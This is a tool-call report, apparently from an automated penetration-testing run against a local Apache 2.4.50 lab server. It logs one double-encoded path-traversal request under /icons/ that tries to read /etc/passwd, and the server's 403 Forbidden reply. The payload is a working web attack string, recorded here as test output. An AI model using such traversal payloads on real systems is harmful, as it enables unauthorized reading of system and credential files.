# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-1
- **Identifier**: icons_double_encode_traversal_
- **Call ID**: 3KZ4olOICvwQAMqZm5rzD438Kp5

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
packet: |
    GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1
    Host: 127.0.0.1:32809
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
    Accept: */*
redirect-times: 0
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [GET] http://127.0.0.1:32809/icons/.%25%2532%2565/.%25%2532%2565/.%25%2532%2565/.%25%2532%2565/etc/passwd (https=false)
[info] request packet (235 bytes):
GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1
Host: 127.0.0.1:32809
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Accept: */*


[info] remote 127.0.0.1:32809 is open
[info] dns: 92ns, connect: 301.421µs, server: 1.468264ms, total: 2.152416ms
[info] response: HTTP/1.1 403 Forbidden (body size: 199)
[info] request packet [size:235] saved to /home/djx/yakit-projects/temp/http-request-3817984568.txt
[info] response packet [size:358] saved to /home/djx/yakit-projects/temp/http-response-1258931334.txt
[info] response packet (358 bytes):
HTTP/1.1 403 Forbidden
Date: Tue, 08 Dec 2026 20:52:13 GMT
Server: Apache/2.4.50 (Unix)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 199

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>403 Forbidden</title>
</head><body>
<h1>Forbidden</h1>
<p>You don't have permission to access this resource.</p>
</body></html>

``````````

## STDERR

(empty)
